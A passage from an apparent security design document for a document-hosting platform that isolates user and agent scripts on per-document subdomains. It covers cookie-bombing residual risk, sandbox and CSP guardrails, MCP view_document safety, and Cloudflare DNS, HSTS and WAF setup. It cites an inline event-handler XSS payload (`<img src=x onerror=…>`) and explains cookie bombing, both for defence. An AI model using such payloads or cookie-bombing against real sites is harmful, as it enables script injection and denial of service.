| **5. `allow-same-origin` only on promoted versions *(declined in Round 8; since adopted, plus operator-written versions, [§10.5](#105-reviewed-versions-only-supersedes-round-8s-option-a))*** | Because promotion (`published_ver`) already works on private documents (`promoteVersionCore`), granting `allow-same-origin` only when `served_ver === published_ver` lets every agent still write and run scripts, while unpromoted versions run opaque (`sandbox="allow-scripts"`, matching `/d/:id/v/:n`) until the operator promotes them once. | **Declined in Round 8 (Kyle chose Option A):** although it would close cookie bombing from unreviewed agent scripts with zero schema change, it comes **at the cost of losing `localStorage`/`IndexedDB` persistence AND disabling the `postMessage` link bridge** (which fails closed on opaque `"null"` origins, §9.2) on newly published private agent tools until promoted. Under **Option A**, `allow-same-origin` applies to every live scripted version (including private `current_ver` and promoted public `published_ver`) so unpromoted agent scripts get storage and the link bridge immediately. |

**Additional non-DoS cookie residuals without PSL:** (a) two cooperating
scripted docs on `<docA>.slopcafe.tech` and `<docB>.slopcafe.tech` within the
same partition can pass small strings (~4 KiB per cookie) via
`Domain=slopcafe.tech` cookies; and (b) a doc that naively stores state in
`document.cookie` instead of `localStorage`/`IndexedDB` can see a sibling's
parent-domain cookie. Authoring guidance should direct scripted tools to use
`localStorage`/`IndexedDB` (strictly origin-isolated even without PSL) and
never rely on `document.cookie`.

**Decided posture (Round 5, updated Rounds 6 & 8):** The
platform never sets or reads cookies on `slopcafe.tech` (never attach
Cloudflare Access). With operator-only scripted opt-in dropped in Round 6 and
**Option A decided in Round 8** (`allow-same-origin` applies to every live
scripted version, including unpromoted private `current_ver` and promoted public
`published_ver`, so unpromoted agent scripts get storage and the link bridge
immediately), domain-wide cookie bombing (cookie-jar nuisance from any scripted
document, including unreviewed private `current_ver` scripts opened by the
operator) cannot be closed without PSL and stays an **accepted, documented
residual risk**, mitigated with
automatic opportunistic `Clear-Site-Data: "cookies"` on any `Cookie`-bearing
`*.slopcafe.tech` request reaching `contentHandler`, manual `slopcafe.tech`
cookie clearing as the guaranteed fallback above 128 KB (`slopcafe.com` login
stays intact; linked from the shell's `"Document not loading?"` help entry), a
**staging cookie-bomb test**, and the server-prepended runtime prelude freezing
`Document.prototype.cookie` and `window.cookieStore` strictly as **defense in
depth** (accident prevention only — not adversarial containment) (§9.1, §14).

### 11.2 Other consumers of rendered `H` (REST/CORS, MCP `read_document`, mobile app, backup & search)

All credentialed machine surfaces stay on `slopcafe.com`, untouched — **but
script-bearing `H` does not reach `view_document` alone**. Every surface that
delivers stored rendered `H` must be accounted for before PR 4a/4b enable scripted
writes:

- **Agent/operator REST & `CORS_ALLOWED_ORIGINS` web clients (`src/serve.ts`,
  `src/cors.ts`):**
  `/d`, `/d/search`, `/d/pack`, `/d/:id/text`, `/s/:slug/text`, `/d/:id/source`,
  `/d/:id/links`, plus Bearer-authenticated `GET /d/:id`, `GET /s/:slug`,
  `GET /d/:id/raw`, and `GET /d/:id/v/:n/raw` (including `CORS_ALLOWED_ORIGINS`
  bearer-only cross-origin access for web operator clients like Flutter Web —
  `src/cors.ts` never emits `Access-Control-Allow-Credentials`).
  - **Guardrail (PR 2 & PR 3):** On app-origin Bearer `/d/:id/raw`,
    `/d/:id/v/:n/raw`, `/d/:id`, and `/s/:slug` byte responses in multi-origin
    mode, keep static `RAW_CSP` (never adding `script-src`), **add bare CSP
    `sandbox`** (opaque origin, zero flags — no `allow-scripts`, no
    `allow-same-origin`, no `allow-popups`) so a browser or webview that ever
    renders an app-origin Bearer response directly still cannot execute scripts
    or touch `slopcafe.com`, **emit `X-Script-Profile: static | scripted`**
    (served version's profile), and **emit credentialed-only
    `X-Doc-Current-Script-Profile: static | scripted`** (writer-preflight
    sibling of `X-Doc-Current-Version`, naming `current_ver`'s profile on `200`
    and `304`, never emitted on anonymous or content-origin responses). In
    `src/cors.ts`, add **`"x-script-profile"`** and
    **`"x-doc-current-script-profile"`** to **`CORS_EXPOSED_RESPONSE_HEADERS`**
    in PR 3 (and add **`"x-doc-script-profile"`** to
    **`CORS_ALLOWED_REQUEST_HEADERS`** in PR 4b when `POST /d` / `PUT /d/:id`
    accept it) so browser clients like Flutter Web can read and send them.
- **MCP `read_document` (rendered AND source), `/d/:id/source`, list, search,
  pack & version-history envelopes (`src/contract.ts`, `src/serve.ts`,
  `src/mcp-tools/read-document.ts`):**
  `read_document` with `representation: "rendered", format: "html"` returns raw
  stored `H` in `content` alongside `sanitizer_v`, while source reads
  (`GET /d/:id/source` and `read_document` with `representation: "source"`)
  return raw unsanitized `S` (not `H`), and list/search/pack endpoints return
  `DocumentListing` / `SearchHit` / `PackDocument` metadata rows.
  **Guardrail (PR 3):** emit script-profile metadata across **all** of these
  surfaces — not just envelopes returning `H`:
  - `script_profile: "static" | "scripted"` on `read_document` (for **both**
    `representation: "rendered"` and `representation: "source"`),
    `GET /d/:id/source` (`ReadSourceResponse` + `X-Script-Profile` header, so
    agents reading source before editing/republishing preserve the profile
    accurately), `view_document`, `VersionListing` (`GET
    /admin/documents/:id/versions` and `include_history: true`), and backup
    records;
  - `current_script_profile: "static" | "scripted" | null` and
    `published_script_profile: "static" | "scripted" | null` on
    `DocumentListingSchema` (automatically covering `GET /admin/documents`,
    `GET /d`, `GET /admin/documents/:id`, `SearchHitSchema` on search,
    `PackDocumentSchema` on context packs, backlinks, and the operator console
    / review queue, §9.1).
  No caller ever has to infer script-bearing HTML or source from `sanitizer_v`
  alone.
- **Mobile app (Flutter — App Links / Universal Links in `src/app-links.ts`):**
  `/.well-known/assetlinks.json` and `/.well-known/apple-app-site-association`
  stay on `slopcafe.com` (mobile apps claim `/d/*` and `/s/*` links on the app
  domain, never `*.slopcafe.tech`), and `src/serve.ts` notes that the Flutter
  app fetches `H` over authenticated `GET /s/:slug` / `GET /d/:id`.
  - **Pre-PR-4b gate:** Before PR 4b opens agent HTTP/MCP scripted write doors
    (PR 4a opens the operator JSON door only), **audit the Flutter app's HTML
    renderer** to verify how it handles `<script>`-bearing `H` (confirming JS
    does not execute inside an unisolated/credentialed WebView, and checking
    `X-Script-Profile: scripted` to either degrade safely or hand off to the
    system browser / Chrome Custom Tabs / `SFSafariViewController`).
    *Outcome:* the audit found the gate unmet in shipped apps, so the server
    now withholds scripted bytes from any `Authorization`-carrying read that
    doesn't opt in with `X-Accept-Script-Profile: scripted`
    (`src/script-withhold.ts`). The app needs no change to be safe; it needs one
    to show the document.
- Write/curation/admin surfaces: `POST /d`, `PUT /d/:id`, `DELETE /d/:id`,
  `PUT /d/:id/{tags,status}`, `/admin/*`, `/d/:id/manage`, `/mcp`.
- **Text derivation, FTS5, and Vectorize (`sanitizer/src/markdown.rs`):**
  `sanitizer/src/markdown.rs` already skips `<script>`, `<style>`, and
  `<noscript>` subtrees (line 150: `"script" | "style" | "noscript" => {}`), so
  `/text`, `read_document format:"markdown"`, FTS5 search, Vectorize chunk
  embeddings, and context packs will not ingest raw JavaScript source.
  **PR 3 requirement for newly admitted interactive elements:** Because
  `markdown.rs` falls through unknown tags transparently by default, newly
  admitted scripted-profile elements (`<canvas>`, `<dialog>`, `<button>`,
  `<input>`, `<select>`, `<textarea>`, `<option>`) must receive explicit
  handling in `sanitizer/src/markdown.rs` (so hidden `<dialog>` UI, `<canvas>`
  fallback text, or form-control labels do not pollute `/text`, FTS5, or
  Vectorize) paired with a **`converter_version()` bump (`awh-md-v2` →
  `awh-md-v3`)** in `sanitizer/src/lib.rs` (PR 3).
  *(Decided in Round 9: accept that scripted versions whose visible content is
  constructed dynamically by JS yield empty or sparse text in `/text`, FTS5,
  Vectorize, and context packs — backed by authoring guidance in
  `skills/publishing.md` to include static semantic markup / title / description
  **and a write-time advisory** in `src/advisories.ts` whenever a scripted
  write's extracted text is empty or sparse.)*
  *Reversed in 4.0 ([agent-face-design](/docs/agent-face-design)):* the text channel
  now carries scripts, data blocks and controls in a compact notation
  (`awh-md-v4`), because for a tool those are the content. What still holds:
  script never runs there, so content it would build stays absent; and
  embeddings don't ingest raw JavaScript.
- **Backup & restore (`src/backup.ts`, `src/backup-format.ts`, issue #9):**
  `POST /admin/restore` re-renders every live version's `H` from retained source
  `S`. Once scripted versions exist, `BackupRecordSchema` (`src/contract.ts`)
  and `src/backup.ts` serialize and replay each **version's** `script_profile`
  — bumping **`BACKUP_FORMAT_VERSION` `1` → `2`** in PR 3 (with v1 backups
  defaulting omitted `script_profile` to `"static"` on restore) — so restore
  re-sanitizes every version through its own matching profile rather than
  silently stripping scripts (or enabling scripts on static versions).
- **Advisories & audit (`src/advisories.ts`, `src/audit.ts`):** `advisories.ts`
  currently reports `<script>` and form/button elements as stripped; scripted
  writes need matching advisory rules **plus a sparse/empty extracted-text
  advisory** (Round 9 decision) nudging agents to include static summary markup
  or a `description` for search and `/text` discoverability. Every scripted
  publish or profile change (by any agent or operator) emits an `audit_events`
  row with actor attribution so abusive or buggy scripted documents can be
  traced and revoked (never logging capability tokens).

### 11.3 MCP & MCP Apps (`docs/design/mcp-apps-design.md`)

All twelve MCP tools (`src/mcp.ts`, `src/mcp-tools/*.ts`, gated via
`src/mcp-toolset.ts`) stay on `slopcafe.com/mcp`, and every `url` returned by
MCP tools (`https://slopcafe.com/d/:id`) stays on the app origin.

**Critical guardrail for `view_document` (MCP Apps, SEP-1865):**
`view_document` (opt-in via `?toolset=full` or `?tools=`, excluded from
`DEFAULT_MCP_TOOLS` since 2026-09-06; post-publish previews on write tools were
withdrawn the same day) delivers sanitized `H` in `structuredContent` to
`src/mcp-app-template.html`. That template runs inside the MCP host's iframe
(with `script-src 'unsafe-inline'` so its own JSON-RPC `postMessage` bridge can
run) and renders `H` in a nested `<iframe id="doc" sandbox="allow-same-origin">`
(no `allow-scripts`), with a **shadow-root degraded fallback** (`#doc-fallback`)
if `srcdoc` fails. As [`mcp-apps-design.md`](/docs/mcp-apps-design) states, that
fallback's safety rests on **"sanitized H is script-free by construction."**

If a scripted version's stored `H` reaches `view_document`:
- In the nested `srcdoc` iframe (`sandbox="allow-same-origin"`, scripts off),
  scripts will not run anyway, leaving interactive docs broken inline.
- In the shadow-root fallback (`#doc-fallback`, populated via
  `fallbackShadow.innerHTML = html`), `<script>` elements inserted via
  `innerHTML` do **not** execute per HTML5, **but `on*=` inline event handlers**
  (e.g., `<img src=x onerror=…>`, as `src/mcp-app-template.html`'s own comment
  notes) **do** execute inside the template's own context with full access to
  the authenticated `postMessage` bridge (`ui/open-link`, proxied `tools/call`).

That behavior is both a strong reason why **`on*=` attributes stay stripped**
(decided in Round 9: require `<script>` + `addEventListener`) and why **scripted
versions must never reach `#doc-fallback`** (nor rely on MCP Apps to execute
document JS). The `view_document` guardrail lands in **PR 3** (before any door
can write scripted versions in PR 4a/4b): when a requested version's profile is
scripted, **`view_document` degrades cleanly to a metadata card** (decided in
Round 9) showing title, description, tags, author, version, a `"Scripted
document"` indicator, and an **"Open on the web"** link
(`https://slopcafe.com/d/:id`), omitting `content` so script-bearing HTML never
reaches `#doc-fallback` or the scriptless nested iframe.

## 12. wrangler / DNS / TLS (`*.slopcafe.tech` on Cloudflare)

In gitignored `wrangler.toml` (modeled in `wrangler.toml.example`):

```toml
workers_dev = false
preview_urls = false

routes = [
  { pattern = "slopcafe.com",      custom_domain = true },
  { pattern = "*.slopcafe.tech/*", zone_name = "slopcafe.tech" },
  # Proxied bare apex for HSTS preload (backed by proxied AAAA @ -> 100::):
  # https://slopcafe.tech returns opaque 404 or HTTPS 302 -> https://slopcafe.com
  # with Strict-Transport-Security: max-age=31536000; includeSubDomains; preload:
  { pattern = "slopcafe.tech/*",   zone_name = "slopcafe.tech" },
]
```

Cloudflare mechanics verified against Cloudflare's Workers, DNS, Ruleset Engine,
and Universal SSL documentation:

- **Workers Custom Domains vs. Workers Routes for wildcards (verified):**
  Cloudflare **Workers Custom Domains (`custom_domain = true`) do NOT support
  wildcards (`*`)** — they accept exact hostnames only (such as `slopcafe.com`).
  Wildcard subdomain matching requires a **Workers Route** (`*.slopcafe.tech/*`)
  explicitly bound to the zone via `zone_name = "slopcafe.tech"` (or `zone_id`).
- **Proxied wildcard DNS record required (verified):** Unlike Custom Domains
  (which auto-provision DNS records), a Workers Route requires an existing
  **proxied (orange-cloud)** DNS record in the `slopcafe.tech` Cloudflare zone
  so Cloudflare's edge accepts traffic for arbitrary `<docid>.slopcafe.tech`
  subdomains:
  - **Type:** `AAAA` (or `A`)
  - **Name:** `*`
  - **Target:** `100::` (RFC 6666 discard IPv6 placeholder — standard for
    Workers-only proxied routes; fails cleanly if the route is ever detached)
  - **Proxy status:** **Proxied** (orange cloud) — supported on **all Cloudflare
    plans, including the Free plan**.
  - **Apex record (required for HSTS preload, decided in Round 5):** also
    create a proxied `AAAA @ → 100::` record for bare `slopcafe.tech` (matched
    by the `slopcafe.tech/*` Workers Route above).
- **Wildcard TLS certificate coverage (verified):** Cloudflare's free
  **Universal SSL** automatically provisions an edge certificate covering both
  the zone apex (`slopcafe.tech`) and **first-level wildcards
  (`*.slopcafe.tech`)**. Because every `<docid>.slopcafe.tech` origin is
  strictly a **single first-level subdomain** (one 26-char `[a-z2-7]` HMAC
  label, never deeper like `a.b.slopcafe.tech`), **Universal SSL covers all
  per-document origins at zero extra cost — no Advanced Certificate Manager
  (ACM) is needed.**
- **TLS, Always Use HTTPS & HSTS (`includeSubDomains; preload`) on `.tech`
  (decided in Round 5):**
  Unlike `.dev` or `.app`, `.tech` is **not** on the browser HSTS preload list,
  and proxied Cloudflare zones answer plain `http://` until switched off (see
  [`../cloudflare-setup.md`](https://github.com/Skylled/slopcafe/blob/main/docs/cloudflare-setup.md)). Because `?t=` capability
  tokens travel in `<docid>.slopcafe.tech` URLs, **SSL/TLS → Edge Certificates →
  Always Use HTTPS** **must** be enabled on `slopcafe.tech` independently of
  `slopcafe.com`.
  **Why HSTS on `<docA>.slopcafe.tech` does NOT protect sibling `<docB>`:**
  Under RFC 6797, `Strict-Transport-Security: max-age=31536000;
  includeSubDomains` sent from `https://<docA>.slopcafe.tech` covers
  `<docA>.slopcafe.tech` and `*.<docA>.slopcafe.tech` only — **not** sibling
  `https://<docB>.slopcafe.tech`. Because visitors never normally visit bare
  `https://slopcafe.tech`, protecting arbitrary sibling `<docid>.slopcafe.tech`
  origins on first visit requires submitting `slopcafe.tech` to the browser
  **HSTS preload list (`hstspreload.org`)**.
  **`hstspreload.org` apex configuration (decided, verified):**
  1. Proxied apex `AAAA @ → 100::` with valid Universal SSL certificate.
  2. Cloudflare **Always Use HTTPS** redirecting `http://slopcafe.tech` →
     `https://slopcafe.tech` on the **same host first** (never jumping directly
     to `https://slopcafe.com` in one hop).
  3. Zone HSTS returning `Strict-Transport-Security: max-age=31536000;
     includeSubDomains; preload` on `https://slopcafe.tech` (which returns
     opaque `404` or an HTTPS `302` → `https://slopcafe.com`, never serving
     documents or APIs).
  4. Submit `slopcafe.tech` to **`hstspreload.org`** during PR 2 production
     rollout.
- **New-zone defaults & `/cdn-cgi/*` (staging & production provisioning
  checklist — required in PR 2):**
  - **`/cdn-cgi/*` caveat:** Cloudflare serves built-in edge endpoints under
    `/cdn-cgi/*` (e.g., `/cdn-cgi/trace`, challenge/email-decode paths) on every
    proxied host outside the Worker, so Worker-level routing alone does not
    remove `/cdn-cgi/*`.
  - **Disable Cloudflare HTML/script-injecting defaults on `slopcafe.tech`:**
    New Cloudflare zones enable **Email Address Obfuscation** (Scrape Shield)
    **by default** (Cloudflare docs note Worker-generated HTML is exempt in
    some paths, but verify and explicitly turn it off). Before enabling
    `CONTENT_ORIGIN`, verify all of the following on the `slopcafe.tech` zone:
    1. **Email Address Obfuscation (Scrape Shield):** **Off** (prevents
       `/cdn-cgi/scripts/…/email-decode.min.js` injection or email rewriting).
    2. **Rocket Loader:** **Off**.
    3. **Cloudflare Web Analytics automatic RUM script injection:** **Off**.
    4. **Bot Fight Mode:** **Off** (or verified not to inject challenge
       scripts/cookies onto iframe `/raw` subresource loads).
    5. **Cloudflare Access / edge login:** **NEVER enabled** on `slopcafe.tech`
       (would set `CF_Authorization` cookies on the content domain, §11.1).
    6. **Always Use HTTPS:** **On**; **HSTS:** `max-age=31536000;
       includeSubDomains; preload` (with proxied apex and `hstspreload.org`
       submission).
    7. **Optional hygiene:** Request Header Transform Rule removing incoming
       `Cookie` on `*.slopcafe.tech` (keeps normal-sized cookies out of Worker
       requests/logs, while remembering it does **not** prevent >128 KB edge
       cookie bombing, §11.1).
- **Required PR 2 WAF & rate-limiting gate (protecting the shared Worker
  request budget):**
  `slopcafe.tech` is a separate Cloudflare zone (settings do not inherit from
  `slopcafe.com`), and `*.slopcafe.tech/*` invokes the **same Worker** serving
  `slopcafe.com`. Without an edge filter, traffic to arbitrary random
  `<garbage>.slopcafe.tech` subdomains consumes the shared Workers invocation
  budget. **Before enabling `CONTENT_ORIGIN` in production (PR 2), provision:**
  1. **WAF Custom Rule on `slopcafe.tech` (action `Block` — NEVER `Managed
     Challenge` or `JS Challenge`)** blocking invalid hosts, methods, and paths
     at the edge *before* the Worker runs. **Why `Block` is mandatory:** a
     Cloudflare Managed Challenge / JS Challenge cannot complete inside a
     cross-site sandboxed `<iframe>`, and even if a `cf_clearance` cookie were
     ever set on `slopcafe.tech`, our opportunistic `Clear-Site-Data: "cookies"`
     would erase it on the next request and trap the user in a loop. *(Note on
     Cloudflare plan operators, verified: regex `matches` requires
     Business/Enterprise, whereas `len()`, `ends_with`, `starts_with`, and
     `wildcard` work on **all plans including Free**.)* A Free-plan-compatible
     `Block` rule blocks requests unless:
     - `http.request.method eq "GET"` (`HEAD` fails closed on the content
       branch anyway because browsers never send `Sec-Fetch-Dest: iframe`/
       `document` on `HEAD`, §4.2), AND
     - (`http.host eq "slopcafe.tech"` OR (`len(http.host) eq 40` for the
       26-char HMAC label + `.slopcafe.tech`, `ends_with(http.host,
       ".slopcafe.tech")`, AND `not (http.host wildcard "*.*.slopcafe.tech")`)),
       AND
     - path starts with `/d/` (covering `/d/:id/raw`, `/d/:id/v/:n/raw`,
       `/d/:id/reset`, and `/d/*` redirects), `/s/`, or `/docs` (or `http.host
       eq "slopcafe.tech"`).
     *(On Business/Enterprise, `http.host matches "^[a-z2-7]{26}\\.slopcafe\\.tech$"`
     tightens the charset check further at the edge.)*
  2. **Zone Rate Limiting rule (action `Block`, NEVER `Managed Challenge`)** on
     `slopcafe.tech` capping burst requests per IP so wildcard abuse cannot
     starve `slopcafe.com`.
  3. **`workers_dev = false` and `preview_urls = false`** in production
     `wrangler.toml` (`wrangler.toml.example` ships `workers_dev = true` for
     zero-DNS onboarding), backed by `withContentOrigin`'s fail-closed host
     check (§4).
- **Single canonical app origin (`www`):** `frame-ancestors https://slopcafe.com`
  matches one exact origin. If `www.slopcafe.com` is also hosted, redirect it
  to `https://slopcafe.com` at Cloudflare's edge rather than serving shells on
  `www`, or `frame-ancestors` will refuse to embed `<docid>.slopcafe.tech`
  inside `www.slopcafe.com`.
- **Unverified / live-staging checks required before production:** End-to-end
  behavior on the live `slopcafe.tech` Cloudflare zone — Universal SSL issuance
  for `*.slopcafe.tech`, Always Use HTTPS + HSTS response headers on both apex
  and wildcard Workers Route responses (`hstspreload.org` eligibility), new-zone
  defaults disabled (confirming zero `/cdn-cgi/` script injection on `/raw`),
  WAF + Rate Limit behavior, the **cookie-bombing test** (actual edge error
  status above 128 KB and whether Custom Error Rules can attach
  `Clear-Site-Data: "cookies"`), and the **dynamic `<link rel="preconnect">` /
  `<link rel="dns-prefetch">` escape check** — is **unverified live** until
  staging deployment (no DNS or Wrangler changes in this design PR) and must be
  verified during PR 2 / PR 4a staging rollout.
- **Local dev & staging (important `localhost` cookie & Safari caveats):**
  `wrangler dev` cannot bind real custom domains; exercise per-document origins
  locally using `APP_ORIGIN = "http://127.0.0.1:8787"` and `CONTENT_ORIGIN =
  "http://localhost:8787"`, generating `http://<docid>.localhost:8787`. Chrome
  and Firefox resolve `*.localhost` to loopback with zero `/etc/hosts` edits
  and give `<docA>.localhost:8787` vs `<docB>.localhost:8787` independent
  `localStorage`/`IndexedDB`. **Two critical local-dev limits:**
  1. **Local dev CANNOT test parent-domain cookie claims:** `localhost` is
     itself treated as a public suffix by browsers, so `<docA>.localhost` and
     `<docB>.localhost` are cross-site to each other and
     `document.cookie = "…; Domain=localhost"` is silently rejected. Any
     parent-domain cookie isolation or cookie-bombing test passes **vacuously**
     on `*.localhost` — **mark all parent-domain cookie and cookie-bombing
     tests staging-only** (real `slopcafe.com` + `*.slopcafe.tech`, or a local
     non-PSL `.test` domain in `/etc/hosts`).
  2. **Safari `*.localhost` resolution:** Safari resolves `*.localhost`
     natively only on **macOS 26 (Safari 26) and later**; earlier macOS
     versions require `dnsmasq` or `/etc/hosts` entries.
  E2E `curl` scripts can also send explicit `Host: <docid>.slopcafe.tech`
  headers against `wrangler dev`. Verify real HTTPS + wildcard TLS + parent
  cookies + Chrome 3P-cookie-blocked / Incognito + Safari storage behavior on
  staging before enabling rung 3 in production.

## 13. Seams summary (files this touches when built)

- `src/env.ts` + `wrangler.toml.example` (and local `wrangler.toml`) —
  `APP_ORIGIN`, `CONTENT_ORIGIN`, `ALLOW_DOCUMENT_SCRIPTS`, `CAP_EPOCH` vars,
  dedicated permanent secret `ORIGIN_LABEL_KEY` (never rotated), and commented
  wildcard + apex Workers Route examples (`*.slopcafe.tech/*`,
  `slopcafe.tech/*`, `zone_name = "slopcafe.tech"`).
- `src/content-origin.ts` (new, pure leaf) — single-reader config helpers
  (`appOrigin`, `contentOrigin`, `allowDocumentScripts`, `capEpoch`), config
  ladder enforcement (failing closed if `CONTENT_ORIGIN` is set without
  `ORIGIN_LABEL_KEY` or valid distinct `APP_ORIGIN`), keyed one-way HMAC
  DNS-label helper `docOriginLabel(publicId, labelKey)`
  (`base32Lower(HMAC-SHA256(labelKey, "awh-doc-origin/v1:" + publicId).slice(0,
  16))`, `/^[a-z2-7]{26}$/`), `docOrigin(env, publicId)`, `parseContentHost(host, env)`
  (lowercase-then-match, distinguishing `<26-char-label>.<content-host>` vs.
  bare apex), and URL builders (`rawSrc`, `versionRawSrc`).
- `src/content-cap.ts` (new, pure leaf) — `mintContentCap` / `verifyContentCap`
  reusing `hmacSha256Hex` + `timingSafeEqual` from `src/auth.ts` (with 64-char
  hex length/charset check before compare, exact string `d`, safe integer
  `v >= 1`), unit-tested like `src/conditional.ts` and `src/session.ts` and
  wired into shells/content handler in PR 2.
- `src/index.ts` — outermost `withContentOrigin` wrapper outside `wrapWithOAuth`
  and `withCors` (dropping `withHeadSupport` on the content branch since `HEAD`
  never carries `Sec-Fetch-Dest: iframe`/`document`; `withHeadSupport` remains
  on the app branch), exact-matching `APP_ORIGIN` host, strictly matching
  `<26-char-label>.slopcafe.tech`, answering bare `slopcafe.tech` apex with
  opaque `404` or HTTPS `302` → `https://slopcafe.com` (for HSTS preload; never
  docs/APIs), and returning opaque `404` for all unknown hosts, plus non-secret
  content-origin diagnostics in `/healthz`.
- `src/serve-policy.ts` — parameterized CSP/sandbox builders
  (`shellCsp(env, publicId)` emitting exact load-bearing `frame-src
  https://<docid>.slopcafe.tech`, `rawCsp(env, { scripted, isVersionPreview })`
  emitting `frame-ancestors https://slopcafe.com`, explicit `worker-src 'none';
  child-src 'none'; frame-src 'none'; object-src 'none'; manifest-src 'none'`,
  and defense-in-depth HTTP CSP `sandbox` on every content-origin `/raw`
  response — `sandbox allow-scripts allow-same-origin` for live scripted,
  `sandbox allow-scripts` for `/v/:n` scripted previews, `sandbox allow-popups
  allow-popups-to-escape-sandbox` for static — plus `script-src 'unsafe-inline'`
  without `'self'`/`eval`/`wasm`, explicit `connect-src 'none'`, `webrtc
  'block'`, and `data:`-only `img-src`/`font-src` on scripted versions; bare
  `sandbox` on app-origin Bearer `/raw`/`/d/:id`/`/s/:slug` in multi-origin mode;
  `iframeSandbox({ scripted, isVersionPreview })`), content hardening headers
  (`Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`),
  and `Cross-Origin-Opener-Policy: same-origin` for app-origin HTML, keeping
  static defaults byte-identical when `CONTENT_ORIGIN` is unset.
- `src/serve-shell.ts` & `src/serve-retired-slug.ts` — update all shells
  (`serveHomepage`, `serveShell`, `serveVersionShell`, `renderShell`,
  `renderVersionShell`) and retired-slug `redirectInterstitial` to read the
  **served version's** script profile and served-version author, emit exact
  per-doc `SHELL_CSP`, COOP, per-document content-origin iframe `src`
  (`https://<docid>.slopcafe.tech/d/:id/raw` with minted capability token for
  private docs and all historical versions), `data-doc-origin` on live scripted
  iframes only (omitted on static shells and opaque `/v/:n` previews so no
  `message` listener is registered there), per-version `sandbox` attribute
  (omitting `allow-same-origin` on `/v/:n` by default), the **strengthened
  visible "Scripted document" badge** naming the **served version's author**
  (HTML-escaped, agent-controlled title visually subordinate; shown to all
  viewers on `/d/:id`, `/s/:slug`, `/` if homepage is scripted, `/d/:id/v/:n`,
  and `redirectInterstitial`), a subtle **"Document not loading?"** help entry
  (covering Safari < 16.4 / old WebViews and cookie-bomb recovery), and "Reset
  saved state" affordance invoking `GET https://<docid>.slopcafe.tech/d/:id/reset`
  inside the iframe (no "Open standalone" link — removed by decision);
  implement the locked-down viewer link & optional fragment `postMessage`
  bridge in `SHELL_SCRIPT` (`/shell.js`) using a real user click on `<a
  href="${parsed.href}" target="_blank" rel="noopener noreferrer">` in a fixed,
  non-shifting chrome bar (never `window.open()`), mandatory `"Leaving Slopcafe
  for <parsed.host>"` confirmation for external hosts (decided in Round 8,
  tightened Round 9: 512-char external cap, full host+path+query length + URL
  fragment disclosure, ~30 s auto-dismiss, Safari fallback dropping the
  activation pre-filter everywhere if the staging test fails), ~700 ms arming
  delay + initial focus on Cancel + ignoring Enter/Space until armed, URL
  hardening, and tightened `/^#[A-Za-z0-9._-]{1,127}$/` fragment sync (§9.1–§9.3).
- `src/serve.ts` — update `serveBySlug` shell iframe `src` + per-version
  profile; add `GET`-only content-branch `serveContentRaw` /
  `serveContentVersionRaw` (enforcing host-to-path binding
  `timingSafeEqual(hostLabel, docOriginLabel(id, ORIGIN_LABEL_KEY))` before D1,
  `Service-Worker` header → `404`, **uniform framed-only gate before D1**
  emitting **`Vary: Sec-Fetch-Dest`** on every branch: `Sec-Fetch-Dest:
  iframe` → serve bytes, `Sec-Fetch-Dest: document` → syntactic `302` to
  `${APP_ORIGIN}/d/:id` or `/d/:id/v/:n` stripping `?t=`, else opaque `404`;
  `SERVED_VER_SQL`, capability-token verification serving exact version `v`,
  opportunistic `Clear-Site-Data: "cookies"` when `Cookie` is present, fixed
  server-prepended scripted runtime prelude on live scripted `/raw` only —
  **always emitting `<!doctype html>\n` first** ahead of `<script>` and any
  Markdown `<style>` theme so `document.compatMode === "CSS1Compat"`, with
  existing static HTML byte-serving untouched and quirks/standards difference
  accepted — combining defense-in-depth `Document.prototype.cookie`/`cookieStore`
  freeze + `window.slopcafe` bridge helper + non-`#` `<a>` click forwarding,
  per-origin **`GET /d/:id/reset`** (`Clear-Site-Data: "storage"`, host-to-path
  bound, `Sec-Fetch-Dest: iframe`) **matched BEFORE the `/d/*` syntactic
  redirect**, defense-in-depth HTTP CSP `sandbox` + hardening headers,
  `If-None-Match` after gate) and syntactic `302` redirects for `/s/*`,
  `/docs*`, and `/d/*` not ending in `/raw` (matched after `/d/:id/reset`);
  restrict app-origin `/raw` in multi-origin mode to Bearer-authenticated API
  reads only (with bare CSP `sandbox`, `X-Script-Profile`, and credentialed-only
  `X-Doc-Current-Script-Profile` on `200` and `304`); include `script_profile`
  in `serveSource` (`GET /d/:id/source`).
- `src/cors.ts` — add **`"x-script-profile"`** and
  **`"x-doc-current-script-profile"`** to **`CORS_EXPOSED_RESPONSE_HEADERS`**
  in PR 3, and add **`"x-doc-script-profile"`** to
  **`CORS_ALLOWED_REQUEST_HEADERS`** in PR 4b (pinned in `test/cors.test.mjs`).
- `migrations/0022_script_profile.sql`, `sanitizer/src/lib.rs`,
  `sanitizer/src/markdown.rs`, `src/sanitizer.ts`, `src/advisories.ts`,
  `src/document-write.ts`, `src/document-read.ts`, `src/document-query.ts`,
  `src/contract.ts`, `src/backup-format.ts`, `src/backup.ts`, `src/audit.ts`,
  `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
  `src/mcp-app-template.html`, `src/openapi.ts`, `openapi.json` (PR 3) —
  per-version `versions.script_profile`, scripted sanitizer profile
  (`sanitize_scripted`) with its own version stamp **`ammonia-scripted-v1.0`**
  (leaving static `sanitizer_version()` untouched at **`ammonia-v1.8`**),
  explicit `markdown.rs` handling for newly admitted interactive elements
  (`<canvas>`, `<dialog>`, `<button>`, `<input>`, `<select>`, `<textarea>`,
  `<option>`) + **`converter_version()` bump (`awh-md-v2` → `awh-md-v3`)**,
  profile in `updateDocumentCore`'s no-op collapse key, `script_profile` added
  across every read, source, listing, search, pack, and version-history
  envelope (`read_document` for both `rendered` and `source`, `/d/:id/source`,
  `view_document`, `VersionListing`, `DocumentListing` `current_script_profile`
  & `published_script_profile` propagating to `SearchHit`/`PackDocument`/
  backlinks, backups), scripted-profile & sparse-text advisories, per-version
  backup/restore preservation (**`BACKUP_FORMAT_VERSION` `1` → `2`**),
  **`OPENAPI_INFO_VERSION` `3.0.2` → `3.1.0`**, audit events, and the MCP Apps
  `view_document` metadata-card degradation (landed in PR 3 before any door can
  write scripted versions).
- `src/document-write.ts`, `src/document-lifecycle.ts`, `src/document-query.ts`,
  `src/pagination.ts`, `src/admin-documents.ts`, `src/contract.ts`,
  `src/openapi.ts`, `openapi.json`, `src/manage.ts`, `src/login.ts`,
  `src/authorize.ts`, `src/console.ts` (PR 4a) — **operator write door ONLY**
  (`POST /admin/documents` & `PUT /admin/documents/:id` optional
